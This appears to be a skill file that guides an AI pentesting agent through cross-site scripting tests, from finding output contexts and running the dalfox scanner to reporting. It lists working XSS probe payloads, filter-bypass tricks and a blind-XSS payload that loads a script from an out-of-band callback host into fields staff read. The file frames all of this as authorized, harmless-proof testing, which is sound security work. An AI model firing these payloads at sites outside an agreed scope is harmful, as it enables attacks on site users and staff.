---
name: xss-testing
description: Use when input comes back in a page or is rendered by a frontend — reflected, stored or DOM XSS. Output contexts, dalfox, blind XSS via interactsh, CSP, harmless proof.
---

# Cross-site scripting

## Ground rules

- Scope, rate limits, the proxy flag of each tool and safe defaults come from the **pentest-tools** skill. Load it before the first tool run.
- `curl` and Python `requests` already go through the recording proxy and trust its CA, so their exchanges can be cited later with `traffic_search`. dalfox needs its `--proxy` flag.
- A scanner hit is a lead. Reproduce it by hand, then save it with `report_finding` and cite the confirming request and response.
- **Harmless payloads only:** `alert(document.domain)`, `console.log` or a DOM marker. Never read real cookies or tokens, never redirect real users, no keyloggers.
- Stored XSS lands in front of other people. Use your own test account and an obscure field, write down where you stored it (`record_fact`), and set the field back after the proof. If that is impossible, say so in the finding.

## Find the output context

Send a unique marker plus special characters (`zq8x7"'<>`) and read where and how it comes back in the **raw** response (`traffic_get`), not in a rendered page:

| Where it lands | What must survive | Probe |
|---|---|---|
| HTML text | `<` | `<img src=x onerror=alert(document.domain)>` |
| Quoted attribute | the quote | `" autofocus onfocus=alert(document.domain) x="` |
| Unquoted attribute | a space | a space, then `onmouseover=alert(document.domain)` |
| `href` / `src` | the scheme | `javascript:alert(document.domain)` |
| String inside `<script>` | quote or `</script>` | `';alert(document.domain);//` or `</script><svg onload=alert(document.domain)>` |
| `{{ }}` evaluated | — | `{{7*7}}`: server-side template injection or client-side template injection, see **injection-other-testing** |

- Encoding tells a lot: `&lt;` is HTML-encoded (safe in text, check attributes). `\"` in JSON is fine unless a frontend puts the value into `innerHTML`.
- **DOM XSS:** in the JavaScript, follow sources (`location.hash`, `location.search`, `postMessage`, `document.referrer`, `localStorage`) into sinks (`innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout` with a string, jQuery `html()` / `$()`). `katana -jc` lists the scripts. curl never runs JavaScript, so prove DOM XSS in a real browser (the **playwright-cli** skill, when it is enabled).

## dalfox

```bash
dalfox scan "<url with param>" -S --format json -o dalfox.json ${HTTP_PROXY:+--proxy "$HTTP_PROXY"}
```

From a recorded request: `dalfox scan -i raw-http req.txt`. A verified (`V`) result still needs a manual reproduction; a reflected (`R`) result is only a lead.

## Blind XSS in back-office views

Start `interactsh-client` (pentest-tools → Out-of-band) and place a payload that loads from the callback host, e.g. `"><script src=https://<oast-host>/x></script>`, in fields staff read later: support tickets, contact forms, order notes, the `User-Agent`. A callback whose `Referer` is an internal or admin page is the proof. Record when and from where it fired; don't collect page content.

## Filters and CSP

- Read `Content-Security-Policy`: `unsafe-inline`, wildcard sources, `data:`, JSONP endpoints on allowed hosts. A strict CSP lowers severity; it does not remove the bug.
- Bypassing filters: other tags and events (`<svg onload>`, `<details open ontoggle>`), case changes, HTML entities inside attributes. Change one thing at a time.

## Report

- Severity: stored and DOM XSS in authenticated areas usually high, reflected usually medium. Lower it for a strict CSP plus `HttpOnly` cookies and no sensitive actions; raise it when an admin view executes it.
- Include the context, the payload, the raw response showing it unencoded, and for stored XSS the page where it fires.
- Fix: context-aware output encoding, no `innerHTML` with untrusted data, a strict CSP, `HttpOnly` session cookies.
